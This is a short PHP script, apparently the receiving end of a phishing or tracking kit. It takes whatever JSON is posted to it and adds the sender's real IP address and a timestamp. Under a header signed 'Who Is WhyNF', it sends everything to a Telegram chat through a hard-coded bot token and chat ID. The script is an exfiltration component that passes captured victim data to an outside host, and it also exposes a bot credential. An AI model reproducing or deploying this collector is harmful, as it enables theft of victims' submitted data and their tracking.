<?php

$BOT_TOKEN = "7243442499:AAHnsatLgg5GCkl96Zmg7GFpeRaoKWylGNs";
$CHAT_ID = "8361119354"; 

$data = json_decode(file_get_contents('php://input'), true);
if (!$data) exit();

$message = "Acces Target Correct . . . / Who Is WhyNF???\n\n";
foreach ($data as $key => $value) {
    if (is_array($value)) $value = implode(", ", $value);
    $message .= ucfirst($key) . ": `" . htmlspecialchars($value) . "`\n";
}
$message .= "IP Asli: `" . $_SERVER['REMOTE_ADDR'] . "`\n";
$message .= "Waktu: `" . date("Y-m-d H:i:s") . "`";

file_get_contents("https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=" . urlencode($message) . "&parse_mode=Markdown");
?>